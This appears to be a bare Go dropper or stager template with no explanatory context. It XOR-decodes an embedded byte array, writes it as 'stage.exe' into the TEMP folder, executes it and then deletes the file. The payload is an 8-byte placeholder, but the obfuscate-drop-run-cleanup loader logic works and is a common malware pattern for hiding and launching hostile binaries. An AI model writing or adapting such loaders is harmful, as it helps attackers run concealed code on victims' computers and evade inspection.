package main

import (
	"os"
	"os/exec"
	"path/filepath"
)

var payload = []byte{0x12, 0x34, 0x56, 0x78, 0x9a, 0xbc, 0xde, 0xf0}

func unmaskXOR(data []byte, key byte) []byte {
	out := make([]byte, len(data))
	for i, b := range data {
		out[i] = b ^ key
	}
	return out
}

func main() {
	buf := unmaskXOR(payload, 0x5a)
	dst := filepath.Join(os.Getenv("TEMP"), "stage.exe")
	if err := os.WriteFile(dst, buf, 0o755); err != nil {
		return
	}
	defer os.Remove(dst)
	cmd := exec.Command(dst)
	_ = cmd.Run()
}
